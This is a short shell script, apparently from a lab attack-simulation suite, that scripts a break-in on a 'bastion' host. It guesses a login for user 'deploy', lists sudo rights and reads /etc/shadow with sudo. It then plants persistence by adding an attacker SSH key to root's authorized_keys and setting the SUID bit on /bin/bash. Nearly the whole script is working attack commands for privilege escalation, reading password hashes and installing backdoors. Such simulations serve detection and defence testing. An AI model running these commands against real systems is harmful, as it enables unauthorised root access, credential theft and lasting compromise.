#!/bin/sh
# From a foothold on the bastion to root: abuse sudo to read password hashes and plant persistence
# (T1078 -> T1548 -> T1003.008).
STEP_TOTAL=3; . /lab/attacks/lib.sh
use_ip
step "Breaking in to the bastion"
guess bastion deploy
break_in bastion "id"
step "Enumerating sudo rights and reading the password hashes"
break_in bastion "sudo -n -l; sudo /usr/bin/cat /etc/shadow > /dev/null"
step "Planting persistence (SSH key + SUID backdoor)"
break_in bastion "sudo /bin/sh -c 'echo attacker-key >> /root/.ssh/authorized_keys'; sudo /bin/chmod u+s /bin/bash"
say "root-level access and persistence on bastion"
done_attack "privilege escalation finished"
